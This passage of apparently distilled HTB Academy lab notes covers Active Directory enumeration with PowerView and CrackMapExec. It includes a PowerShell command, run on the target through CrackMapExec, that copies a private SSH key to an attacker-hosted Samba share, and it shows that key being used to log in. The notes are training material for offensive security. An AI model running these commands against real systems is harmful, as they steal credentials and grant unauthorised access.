- [Reversible-encryption accounts, PowerView form] `Get-DomainUser -Identity * | ? {$_.useraccountcontrol -like '*ENCRYPTED_TEXT_PWD_ALLOWED*'} | select samaccountname,useraccountcontrol` is the PowerView alternative to the Get-ADUser -band 128 filter (author calls it less efficient).

###HTB Academy Part 34 - Using CrackMapExec
source: knowledge/3bdo-fathi/htb-academy/htb-academy-part-34-using-crackmapexec.md
- [Exfil from target to attacker-hosted Samba share] Install samba on the attacker box and add a guest-writable share to /etc/samba/smb.conf: `[share]` with `path = /home/<user>`, `available = yes`, `valid users = nobody`, `read only = no`, `browsable = yes`, `public = yes`, `writable = yes`, `guest ok = yes`; then `sudo service smbd restart`. The post also does `chmod 777 ~` (broad, restore afterwards). Pull a file off the target through CME exec: `crackmapexec smb <target-IP> -u Administrator -p '<pw>' --local-auth -x "powershell.exe -c \"Copy-Item 'C:\Users\Administrator\Desktop\julio_keys' -Destination '\\\\<attacker-IP>\\share\\julio_keys'\""`; confirm with `ls julio_keys`, then use the key with `crackmapexec ssh <target-IP> -u julio --key-file julio_keys`. Alternative to `--get-file` when the target can reach the attacker over SMB.
